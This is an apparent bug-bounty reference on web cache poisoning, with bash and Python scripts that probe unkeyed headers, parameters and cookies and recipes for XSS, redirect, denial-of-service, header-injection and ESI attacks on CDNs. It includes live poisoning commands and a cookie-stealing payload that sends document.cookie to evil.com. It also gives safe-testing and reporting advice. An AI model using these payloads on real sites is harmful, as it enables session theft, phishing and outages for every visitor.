# Web Cache Poisoning Patterns - Complete Reference

## Overview

Web Cache Poisoning exploits the disconnect between what a cache uses as a key (to determine if a cached response can be served) and what the origin server uses to generate the response. If an attacker can influence the response through inputs that are NOT part of the cache key ("unkeyed" inputs), they can poison the cached response and serve malicious content to all subsequent visitors.

**Bounty Range**: $2,000 - $15,000 (XSS via cache can reach $25,000+)

---

## 1. Fundamentals

### Cache Key vs Response Generation

```
                    ┌──────────────┐
Request ──────────► │  Cache Layer │
                    │              │
Cache Key =         │  Key:        │
  Method + Host +   │  GET + host  │
  Path + (some      │  + /page     │
  query params)     │              │      ┌──────────────┐
                    │  Miss? ──────┼────► │ Origin Server│
Unkeyed inputs:     │              │      │              │
  X-Forwarded-Host  │  Store resp  │◄─────│ Uses ALL     │
  X-Forwarded-Proto │  with key    │      │ headers to   │
  Cookies           │              │      │ generate     │
  Some headers      │  Hit? ───────┼──►   │ response     │
                    └──────────────┘      └──────────────┘

POISONING: Unkeyed input affects response → cached → served to victims
```

### Cache Indicators in Responses

```bash
# Check for caching behavior
curl -sI https://target.com/page | grep -iE "cache|age|x-cache|cf-cache|cdn|vary|pragma"

# Common cache headers:
# X-Cache: HIT / MISS
# CF-Cache-Status: HIT / MISS / DYNAMIC   (Cloudflare)
# X-Cache-Status: HIT / MISS              (Nginx)
# Age: 300                                (seconds since cached)
# Cache-Control: public, max-age=3600
# Vary: Accept-Encoding, Cookie
# X-Varnish: 123456 789012               (Varnish - two numbers = HIT)
# X-Served-By: cache-xxx                 (Fastly)
# X-CDN: Imperva / Akamai / etc
```

---

## 2. Unkeyed Input Discovery

### 2.1 Manual Header Testing

```bash
#!/bin/bash
# Test common unkeyed headers
TARGET="https://target.com/cacheable-page"
CANARY="CACHEPOISONTEST123"

# Headers to test
HEADERS=(
  "X-Forwarded-Host: ${CANARY}"
  "X-Forwarded-Scheme: ${CANARY}"
  "X-Forwarded-Proto: ${CANARY}"
  "X-Original-URL: /${CANARY}"
  "X-Rewrite-URL: /${CANARY}"
  "X-Forwarded-For: ${CANARY}"
  "X-Host: ${CANARY}"
  "X-Forwarded-Server: ${CANARY}"
  "X-Real-IP: ${CANARY}"
  "X-Custom-IP-Authorization: ${CANARY}"
  "X-Originating-IP: ${CANARY}"
  "Forwarded: host=${CANARY}"
  "True-Client-IP: ${CANARY}"
  "CF-Connecting-IP: ${CANARY}"
  "Fastly-Client-IP: ${CANARY}"
  "X-Azure-Ref: ${CANARY}"
  "X-Debug: ${CANARY}"
  "X-Requested-With: ${CANARY}"
  "X-Original-Url: /${CANARY}"
  "X-Override-Url: /${CANARY}"
  "X-Forwarded-Port: ${CANARY}"
  "X-Forwarded-Prefix: /${CANARY}"
  "Origin: https://${CANARY}"
)

echo "=== Unkeyed Header Discovery ==="
echo "Target: $TARGET"
echo "Canary: $CANARY"
echo

for header in "${HEADERS[@]}"; do
  HEADER_NAME=$(echo "$header" | cut -d: -f1)

  # Add cache buster to ensure fresh response
  BUSTER="cb=$(date +%s%N)"
  URL="${TARGET}?${BUSTER}"

  # Send request with test header
  RESPONSE=$(curl -s -H "$header" "$URL")

  # Check if canary appears in response
  if echo "$RESPONSE" | grep -q "$CANARY"; then
    echo "[REFLECTED] $HEADER_NAME -> Canary found in response!"

    # Check where it's reflected
    CONTEXT=$(echo "$RESPONSE" | grep -oP ".{0,50}${CANARY}.{0,50}" | head -3)
    echo "  Context: $CONTEXT"
  fi
done
```

### 2.2 Unkeyed Query Parameter Testing

```bash
#!/bin/bash
# Some caches exclude certain query parameters from the cache key
TARGET="https://target.com/page"
CANARY="POISON_TEST_$(date +%s)"

# Common parameters that might be unkeyed
PARAMS=(
  "utm_source=${CANARY}"
  "utm_medium=${CANARY}"
  "utm_campaign=${CANARY}"
  "utm_content=${CANARY}"
  "utm_term=${CANARY}"
  "fbclid=${CANARY}"
  "gclid=${CANARY}"
  "mc_cid=${CANARY}"
  "mc_eid=${CANARY}"
  "cb=${CANARY}"
  "_=${CANARY}"
  "ref=${CANARY}"
  "source=${CANARY}"
  "tracking=${CANARY}"
)

echo "=== Unkeyed Query Parameter Discovery ==="

for param in "${PARAMS[@]}"; do
  PARAM_NAME=$(echo "$param" | cut -d= -f1)

  # Request 1: with parameter
  curl -s -o /tmp/cache_with.txt -D /tmp/cache_headers_with.txt \
    "${TARGET}?${param}"

  # Request 2: without parameter (same cache key if param is unkeyed)
  curl -s -o /tmp/cache_without.txt -D /tmp/cache_headers_without.txt \
    "${TARGET}"

  # If responses are identical AND canary is in response, param is reflected but unkeyed
  if grep -q "$CANARY" /tmp/cache_with.txt; then
    echo "[REFLECTED] ?${PARAM_NAME} -> Value reflected in response"

    # Now check if it's unkeyed: send poisoned request, then check clean request
    # Add a unique cache buster first to get a fresh cache slot
    SLOT="unique_slot_${RANDOM}"
    curl -s "${TARGET}?slot=${SLOT}&${param}" > /dev/null

    # Fetch without the parameter but same cache slot
    CACHED=$(curl -s "${TARGET}?slot=${SLOT}")
    if echo "$CACHED" | grep -q "$CANARY"; then
      echo "  [VULN] Parameter is UNKEYED and REFLECTED - Cache Poisoning possible!"
    fi
  fi
done
```

### 2.3 Unkeyed Cookie Testing

```bash
#!/bin/bash
TARGET="https://target.com/page"
CANARY="COOKIE_POISON_TEST"

# Test if cookies affect response but aren't in cache key
COOKIES=(
  "language=${CANARY}"
  "locale=${CANARY}"
  "region=${CANARY}"
  "theme=${CANARY}"
  "currency=${CANARY}"
  "tracking_id=${CANARY}"
  "preferences=${CANARY}"
)

for cookie in "${COOKIES[@]}"; do
  COOKIE_NAME=$(echo "$cookie" | cut -d= -f1)
  BUSTER="cb=${RANDOM}"

  # Send request with cookie
  RESPONSE=$(curl -s -b "$cookie" "${TARGET}?${BUSTER}")

  if echo "$RESPONSE" | grep -q "$CANARY"; then
    echo "[REFLECTED] Cookie '${COOKIE_NAME}' reflected in response"

    # Verify it's unkeyed: request without cookie should return poisoned response
    CACHED=$(curl -s "${TARGET}?${BUSTER}")
    if echo "$CACHED" | grep -q "$CANARY"; then
      echo "  [VULN] Cookie is UNKEYED and REFLECTED - Cache Poisoning possible!"
    fi
  fi
done
```

### 2.4 Param Miner Technique (Manual)

```bash
#!/bin/bash
# Replicate Burp's Param Miner header discovery
TARGET="https://target.com/page"

# Generate a baseline response (to diff against)
BUSTER="baseline_$(date +%s)"
BASELINE=$(curl -s "${TARGET}?${BUSTER}")
BASELINE_HASH=$(echo "$BASELINE" | md5sum | cut -d' ' -f1)

# Test headers from a comprehensive wordlist
# Using a subset here - full list at: https://github.com/danielmiessler/SecLists
HEADERS_FILE="/tmp/header_wordlist.txt"
cat > "$HEADERS_FILE" << 'HEADERLIST'
X-Forwarded-Host
X-Forwarded-Scheme
X-Forwarded-Proto
X-Forwarded-Port
X-Forwarded-Prefix
X-Original-URL
X-Rewrite-URL
X-Host
X-Forwarded-Server
X-HTTP-Method-Override
X-Real-IP
X-Remote-IP
X-Client-IP
X-Custom-IP-Authorization
X-Originating-IP
X-Remote-Addr
Forwarded
True-Client-IP
CF-Connecting-IP
Fastly-Client-IP
X-Cluster-Client-IP
X-Original-Forwarded-For
X-ProxyUser-IP
X-Backend-Host
X-Request-URI
X-Amz-Website-Redirect-Location
HEADERLIST

while IFS= read -r header; do
  BUSTER="test_$(date +%s%N)"
  CANARY="poisontest_${RANDOM}"

  RESPONSE=$(curl -s -H "${header}: ${CANARY}" "${TARGET}?${BUSTER}")
  RESP_HASH=$(echo "$RESPONSE" | md5sum | cut -d' ' -f1)

  # Check if response differs from baseline OR canary is reflected
  if [ "$RESP_HASH" != "$BASELINE_HASH" ] || echo "$RESPONSE" | grep -q "$CANARY"; then
    echo "[INTERESTING] Header '${header}' affects response"
    if echo "$RESPONSE" | grep -q "$CANARY"; then
      echo "  -> Canary REFLECTED in response body"
    else
      echo "  -> Response differs from baseline (check manually)"
    fi
  fi
done < "$HEADERS_FILE"
```

---

## 3. Attack Patterns

### 3.1 XSS via Cache Poisoning

**Pattern**: Unkeyed header value reflected in HTML response without encoding, then cached.

```bash
# Step 1: Identify reflection point
curl -s -H "X-Forwarded-Host: TESTCANARY" \
  "https://target.com/page?cb=test1" | grep "TESTCANARY"

# Common reflection points:
# <link rel="canonical" href="https://TESTCANARY/page">
# <script src="https://TESTCANARY/static/app.js"></script>
# <meta property="og:url" content="https://TESTCANARY/page">
# <base href="https://TESTCANARY/">

# Step 2: Craft XSS payload based on context

# Context: href/src attribute
# <script src="https://REFLECTED/static/app.js">
curl -s -H 'X-Forwarded-Host: evil.com/xss.js?ignore=' \
  "https://target.com/page?cb=test2"

# Context: canonical link
# <link rel="canonical" href="https://REFLECTED/page">
curl -s -H 'X-Forwarded-Host: "><script>alert(document.domain)</script>' \
  "https://target.com/page?cb=test3"

# Context: meta tag
# <meta property="og:url" content="https://REFLECTED/page">
curl -s -H 'X-Forwarded-Host: "/><script>alert(1)</script><meta x="' \
  "https://target.com/page?cb=test4"

# Step 3: Poison the cache (without cache buster!)
# WARNING: This affects real users - only do on test/staging or with explicit permission
curl -s -H 'X-Forwarded-Host: evil.com"><script>alert(document.domain)</script>' \
  "https://target.com/page"

# Step 4: Verify poison - request without the header
curl -s "https://target.com/page" | grep "alert"
# If XSS payload appears -> cache is poisoned
```

### 3.2 Redirect Poisoning

**Pattern**: X-Forwarded-Host or similar header controls redirect destination, response is cached.

```bash
# Step 1: Identify redirect behavior
curl -sI -H "X-Forwarded-Host: evil.com" \
  "https://target.com/login" | grep -i "location"

# Response: Location: https://evil.com/login
# If this response is cached (301/302 with cache headers):

# Step 2: Poison the cache
curl -s -H "X-Forwarded-Host: evil.com" \
  "https://target.com/login"

# Step 3: All users visiting /login are redirected to evil.com
# Impact: phishing, credential theft

# Variation: X-Forwarded-Scheme
curl -sI -H "X-Forwarded-Scheme: http" \
  "https://target.com/page"
# Response: Location: https://target.com/page  (redirect to HTTPS)
# If Scheme is reflected and cached:
curl -sI -H "X-Forwarded-Scheme: nothttps" \
  "https://target.com/page"
# May cause redirect loop or error that gets cached

# Variation: X-Forwarded-Proto
curl -sI -H "X-Forwarded-Proto: http" \
  "https://target.com/secure-page"
# May trigger HTTP->HTTPS redirect with poisoned host
```

### 3.3 DoS via Cache Poisoning

**Pattern**: Cause error responses to be cached, denying service to all users.

```bash
# Method 1: Oversized header
curl -s -H "X-Forwarded-Host: $(python3 -c 'print("A"*10000)')" \
  "https://target.com/page"
# May cause 400 Bad Request or 502 Bad Gateway that gets cached

# Method 2: Invalid protocol
curl -s -H "X-Forwarded-Proto: xyz" \
  "https://target.com/page"
# May cause application error that gets cached

# Method 3: Invalid characters in header
curl -s -H "X-Forwarded-Host: target.com:xxx" \
  "https://target.com/page"
# Port parsing error → 500 Internal Server Error → cached

# Method 4: Trigger WAF block that gets cached
curl -s -H "X-Forwarded-Host: <script>alert(1)</script>" \
  "https://target.com/page"
# WAF blocks request, 403 response gets cached for everyone

# Method 5: Illegal URL path (X-Original-URL)
curl -s -H "X-Original-URL: /nonexistent/path/that/triggers/404" \
  "https://target.com/real-page"
# 404 cached for /real-page
```

### 3.4 Response Header Injection via Cache

```bash
# If CRLF injection possible in unkeyed input:
curl -s -H "X-Forwarded-Host: target.com%0d%0aSet-Cookie: session=evil" \
  "https://target.com/page"

# If cached, all visitors receive the injected Set-Cookie header
# Can be used for: session fixation, XSS via cookie, CSRF token override
```

### 3.5 Internal Cache Poisoning

**Pattern**: Application-level caches (not CDN) that cache partial responses or template fragments.

```bash
# Some frameworks cache rendered fragments internally
# These internal caches may use different keys than the CDN

# Next.js internal cache
curl -s -H "X-Forwarded-Host: evil.com" \
  "https://target.com/_next/data/BUILD_ID/page.json"

# Ruby on Rails fragment caching
# If fragment cache key doesn't include all user-controlled inputs

# Django template fragment caching
# Cached fragments may include user-controlled data
```

---

## 4. Framework-Specific Patterns

### 4.1 Next.js

```bash
# Next.js data routes are often cacheable
# /_next/data/<buildId>/<page>.json

# Step 1: Find build ID
BUILD_ID=$(curl -s https://target.com | grep -oP '/_next/data/([^/]+)/' | head -1 | cut -d/ -f4)
echo "Build ID: $BUILD_ID"

# Step 2: Test data route caching
curl -sI "https://target.com/_next/data/${BUILD_ID}/index.json" | grep -i cache

# Step 3: Test for unkeyed inputs
curl -s -H "X-Forwarded-Host: evil.com" \
  "https://target.com/_next/data/${BUILD_ID}/index.json" | head -20

# Next.js middleware poisoning
# Middleware may use x-forwarded-host for URL construction
curl -s -H "X-Forwarded-Host: evil.com" \
  -H "X-Invoke-Path: /api/auth" \
  "https://target.com/api/auth"

# Next.js ISR (Incremental Static Regeneration) poisoning
# ISR pages are regenerated on request and cached
# If regeneration uses unkeyed headers, poison persists for revalidation period
```

### 4.2 Cloudflare

```bash
# Cloudflare caching behavior
# CF-Cache-Status: HIT / MISS / EXPIRED / DYNAMIC / BYPASS

# Check what's cached
curl -sI "https://target.com/page" | grep -i "cf-cache-status"

# Cloudflare respects standard cache headers but also:
# - Caches based on Page Rules
# - Has "Cache Everything" option
# - Cache API in Workers

# Test unkeyed headers with Cloudflare
curl -s -H "X-Forwarded-Host: evil.com" \
  "https://target.com/page?cf_cache_bypass=true"  # try to bypass cache for testing

# Cloudflare Transform Rules may add unkeyed behavior
# Custom headers added by Cloudflare workers may be unkeyed

# Cloudflare cache key customization
# If the site uses custom cache keys, some parameters may be excluded
```

### 4.3 Akamai

```bash
# Akamai cache headers
# X-Cache: TCP_HIT / TCP_MISS
# X-Cache-Key: shows what's in the cache key (if exposed)
# Pragma: akamai-x-get-cache-key (debug header)

# Step 1: Try to expose cache key
curl -sI -H "Pragma: akamai-x-get-cache-key" \
  "https://target.com/page" | grep -i "x-cache-key"

# Step 2: Akamai-specific unkeyed inputs
# Akamai may strip or normalize certain headers before checking cache
# but pass them to origin

# Step 3: Test edge-side includes (ESI)
curl -s -H "X-Forwarded-Host: evil.com" \
  "https://target.com/page" | grep -i "esi:include"

# ESI injection
curl -s -H "X-Forwarded-Host: evil.com\"><esi:include src=\"/steal-cookies\"/>" \
  "https://target.com/page"
```

### 4.4 Varnish

```bash
# Varnish cache headers
# X-Varnish: 12345 67890  (two numbers = HIT, one number = MISS)
# X-Cache: HIT / MISS
# Via: 1.1 varnish (Varnish/6.x)

# Step 1: Identify Varnish
curl -sI "https://target.com/page" | grep -i "varnish\|x-varnish\|via.*varnish"

# Step 2: Varnish default configuration often excludes these from cache key:
# - X-Forwarded-For
# - X-Forwarded-Host (sometimes)
# - Cookie (for static assets)

# Step 3: Test cache key boundaries
# Varnish default: hash URL + Host header
# Custom VCL may add/remove items from hash

# Varnish-specific: test Vary header handling
curl -sI "https://target.com/page" | grep -i "vary"
# If Vary doesn't include a header that affects response → unkeyed

# Varnish purge bypass
curl -s -X PURGE "https://target.com/page"  # may work if PURGE allowed
curl -s -X BAN "https://target.com/page"     # Varnish BAN
```

### 4.5 Fastly

```bash
# Fastly cache headers
# X-Served-By: cache-xxx-xxx
# X-Cache: HIT / MISS
# X-Cache-Hits: 5
# X-Timer: S1234567890.123456,VS0,VE50

# Fastly-specific tests
curl -sI -H "Fastly-Debug: 1" \
  "https://target.com/page" | grep -iE "fastly|x-cache|x-served"

# Fastly shielding: requests go through multiple Fastly POPs
# Poisoning one POP may not affect all users

# Fastly surrogate keys
# If application uses surrogate keys for cache invalidation,
# the keys might be exposed in headers
curl -sI "https://target.com/page" | grep -i "surrogate"
```

---

## 5. Detection Logic

### 5.1 Automated Cache Poisoning Detection Flow

```
1. CDN/CACHE IDENTIFICATION
   ├── Check response headers for cache indicators
   ├── Identify CDN provider (Cloudflare, Akamai, Fastly, Varnish, etc.)
   ├── Check if responses are cacheable (Cache-Control, Age, ETag)
   └── Map which URL patterns are cached vs dynamic

2. UNKEYED INPUT DISCOVERY
   ├── For each cacheable URL:
   │   ├── Test common unkeyed headers (with cache buster)
   │   │   ├── Send request with header + unique canary
   │   │   ├── Check if canary appears in response body
   │   │   └── If reflected: header value affects response
   │   ├── Test unkeyed query parameters
   │   ├── Test unkeyed cookies
   │   └── Record all reflected/unkeyed inputs
   └── Prioritize: headers reflected in HTML/JS context

3. REFLECTION ANALYSIS
   ├── Determine reflection context (HTML, JS, attribute, URL, header)
   ├── Test for encoding/sanitization of reflected value
   ├── Determine exploitability (XSS, redirect, DoS)
   └── Craft appropriate payload for context

4. CACHE POISONING VERIFICATION
   ├── Send request WITH unkeyed input (no cache buster)
   ├── Wait for cache to store response
   ├── Send request WITHOUT unkeyed input
   ├── Check if poisoned response is served
   └── Verify: response contains attacker payload without the trigger header

5. IMPACT ASSESSMENT
   ├── Duration: how long does poison persist? (check max-age)
   ├── Scope: how many users affected? (all visitors to that URL)
   ├── Severity: XSS > redirect > DoS > info-leak
   └── Self-healing: does cache expire? or persist indefinitely?
```

### 5.2 Detection Script

```python
#!/usr/bin/env python3
"""Cache poisoning detection script"""

import requests
import time
import hashlib
import random
import string
import sys

class CachePoisonScanner:
    UNKEYED_HEADERS = [
        "X-Forwarded-Host",
        "X-Forwarded-Scheme",
        "X-Forwarded-Proto",
        "X-Forwarded-Port",
        "X-Forwarded-Prefix",
        "X-Original-URL",
        "X-Rewrite-URL",
        "X-Host",
        "X-Forwarded-Server",
        "Forwarded",
        "X-Real-IP",
        "X-Custom-IP-Authorization",
        "X-Originating-IP",
        "True-Client-IP",
        "CF-Connecting-IP",
        "Fastly-Client-IP",
        "Origin",
        "X-Override-URL",
        "X-Amz-Website-Redirect-Location",
    ]

    def __init__(self, target_url):
        self.target = target_url
        self.session = requests.Session()
        self.canary_prefix = "cptest" + ''.join(random.choices(string.ascii_lowercase, k=6))

    def _cache_buster(self):
        return f"cb={''.join(random.choices(string.ascii_lowercase, k=8))}"

    def detect_cache(self):
        """Detect caching behavior."""
        print("=== Cache Detection ===")
        r1 = self.session.get(f"{self.target}?{self._cache_buster()}")
        cache_headers = {k: v for k, v in r1.headers.items()
                        if any(x in k.lower() for x in ['cache', 'age', 'cdn', 'varnish', 'via', 'cf-'])}
        print(f"Cache headers: {cache_headers}")

        # Check if response is cacheable
        cc = r1.headers.get('Cache-Control', '')
        is_cacheable = 'no-store' not in cc and 'private' not in cc
        print(f"Cacheable: {is_cacheable} (Cache-Control: {cc})")

        return is_cacheable, cache_headers

    def find_reflected_headers(self):
        """Find headers whose values are reflected in the response."""
        print("\n=== Reflected Header Discovery ===")
        findings = []

        for header in self.UNKEYED_HEADERS:
            canary = f"{self.canary_prefix}_{header.lower().replace('-','_')}"
            buster = self._cache_buster()

            try:
                r = self.session.get(
                    f"{self.target}?{buster}",
                    headers={header: canary},
                    timeout=10
                )

                if canary in r.text:
                    # Find context
                    idx = r.text.find(canary)
                    context = r.text[max(0, idx-50):idx+len(canary)+50]
                    print(f"[REFLECTED] {header}")
                    print(f"  Context: ...{context}...")
                    findings.append({
                        'header': header,
                        'canary': canary,
                        'context': context,
                        'buster': buster
                    })
            except Exception as e:
                pass

        return findings

    def verify_cache_poisoning(self, header, payload):
        """Verify that a poisoned response is cached and served."""
        print(f"\n=== Verifying Cache Poisoning: {header} ===")

        # Use a unique path/param to avoid affecting real users
        test_param = f"cpverify={''.join(random.choices(string.ascii_lowercase, k=10))}"
        test_url = f"{self.target}?{test_param}"

        # Step 1: Send poisoned request
        print(f"  Sending poisoned request...")
        r_poison = self.session.get(test_url, headers={header: payload})

        if payload not in r_poison.text:
            print(f"  Payload not reflected in response - aborting")
            return False

        # Step 2: Wait briefly for cache storage
        time.sleep(1)

        # Step 3: Request WITHOUT the header
        print(f"  Sending clean request (no header)...")
        r_clean = self.session.get(test_url)

        if payload in r_clean.text:
            print(f"  [CONFIRMED] Cache poisoning successful!")
            print(f"  Poisoned response served without trigger header")
            return True
        else:
            print(f"  Cache poisoning not confirmed (may need timing adjustment)")
            return False

    def scan(self):
        """Run full cache poisoning scan."""
        cacheable, headers = self.detect_cache()
        if not cacheable:
            print("Warning: Response appears non-cacheable, continuing anyway...")

        findings = self.find_reflected_headers()

        if not findings:
            print("\nNo reflected unkeyed inputs found.")
            return

        print(f"\nFound {len(findings)} reflected inputs. Testing cache poisoning...")
        for finding in findings:
            self.verify_cache_poisoning(finding['header'], finding['canary'])


if __name__ == '__main__':
    url = sys.argv[1] if len(sys.argv) > 1 else "https://target.com/"
    scanner = CachePoisonScanner(url)
    scanner.scan()
```

---

## 6. Test Procedures

### 6.1 Step-by-Step Cache Poisoning Test

```
PREPARATION
□ Identify target URLs that are cached (static pages, landing pages, product pages)
□ Note Cache-Control / max-age values
□ Identify CDN provider
□ Set up Burp Suite with Param Miner extension (or use manual script above)

PHASE 1: DISCOVERY (Safe - uses cache busters)
□ For each cached URL:
  □ Test all unkeyed headers with unique cache buster
  □ Note which headers are reflected in response
  □ Note reflection context (HTML, JS, attribute, URL)
  □ Test unkeyed query parameters
  □ Test unkeyed cookies

PHASE 2: VERIFICATION (Controlled - uses unique test param)
□ For each reflected unkeyed input:
  □ Send request with harmless canary (no cache buster)
  □ Wait for cache TTL
  □ Request same URL without the header
  □ Confirm canary appears in clean response
  □ If confirmed: CACHE POISONING VERIFIED

PHASE 3: EXPLOITATION ASSESSMENT (DO NOT EXECUTE ON PRODUCTION)
□ Determine exploitability:
  □ HTML context → XSS payload
  □ JS context → XSS via script injection
  □ URL context → redirect payload
  □ Any context → DoS via error response
□ Calculate impact:
  □ Cache TTL = duration of poison
  □ Cache scope = CDN-wide or per-POP
  □ Affected pages = all cached URLs with same behavior

REPORTING
□ Document: unkeyed input, reflection context, cache behavior
□ Provide: safe reproduction steps (with cache buster)
□ Note: DO NOT poison production caches in PoC
□ Recommend: add input to cache key or sanitize
```

### 6.2 Safe Testing Methodology

```bash
# IMPORTANT: Never poison production caches without explicit permission
# Use these safe testing techniques:

# 1. Always use cache busters during discovery
curl -s -H "X-Forwarded-Host: test" \
  "https://target.com/page?cachebuster=unique_random_string_12345"

# 2. Use unique URL paths that won't affect real users
curl -s -H "X-Forwarded-Host: test" \
  "https://target.com/page?cptest=unique_test_identifier"

# 3. Test on staging/development environments if available
curl -s -H "X-Forwarded-Host: test" \
  "https://staging.target.com/page"

# 4. For PoC: use harmless canary values, not actual XSS payloads
# GOOD: X-Forwarded-Host: cache-poison-poc-12345.example.com
# BAD:  X-Forwarded-Host: "><script>alert(1)</script>

# 5. Document that full exploitation is possible without actually doing it
# Show: header reflected → response cached → cached response served
# Explain: attacker could replace canary with XSS/redirect payload
```

---

## 7. Bounty Ranges

| Impact | Typical Bounty | Severity |
|---|---|---|
| XSS via cache poisoning (stored XSS at scale) | $5,000 - $25,000 | Critical |
| Open redirect via cache poisoning | $2,000 - $8,000 | High |
| DoS via error caching | $1,000 - $5,000 | Medium-High |
| Response header injection via cache | $2,000 - $10,000 | High |
| Session fixation via cached Set-Cookie | $3,000 - $12,000 | High |
| Limited scope (single page, short TTL) | $500 - $2,000 | Medium |
| CDN-wide poisoning (all POPs) | $10,000 - $25,000+ | Critical |

**Factors that increase bounty**:
- Affects high-traffic pages (login, homepage, checkout)
- Long cache TTL (hours/days vs minutes)
- CDN-wide impact (not just one edge server)
- Can be escalated to stored XSS
- Affects authenticated pages (session hijacking potential)

---

## 8. Report Template

```
Title: Web Cache Poisoning via [Unkeyed Header] on [URL] Leading to [XSS/Redirect/DoS]

## Summary
The application at [URL] reflects the value of the [header name] header in
[HTML/JS/URL context] without sanitization. This header is not included in
the cache key by [CDN provider], allowing an attacker to poison the cached
response and serve [malicious content] to all visitors.

## Severity
[Critical/High] - CVSS: X.X

## Steps to Reproduce
1. Send the following request (with cache buster for safe testing):
   ```
   GET /page?cachebuster=test123 HTTP/2
   Host: target.com
   X-Forwarded-Host: CANARY_VALUE
   ```
2. Observe that "CANARY_VALUE" appears in the response at [location]
3. Send the same request WITHOUT the cache buster
4. Wait 1-2 seconds for cache to store the response
5. Send a clean request (without X-Forwarded-Host header)
6. Observe that the cached response still contains "CANARY_VALUE"

## Impact
- Cache TTL: [X seconds/minutes/hours]
- Affected pages: [list of pages with same behavior]
- Exploitation: attacker could replace CANARY_VALUE with:
  - XSS payload: `"><script>document.location='https://evil.com/steal?c='+document.cookie</script>`
  - Redirect: `evil.com` (for phishing)
- All visitors would receive the poisoned response for the cache TTL duration

## Note
I have NOT poisoned the production cache. All testing was performed with
unique cache busters to ensure no impact on real users.

## Remediation
- Add the X-Forwarded-Host header to the cache key (Vary header)
- Sanitize/validate X-Forwarded-Host before using in response
- Use allowlist for X-Forwarded-Host values
- Consider disabling the header at the CDN level
```
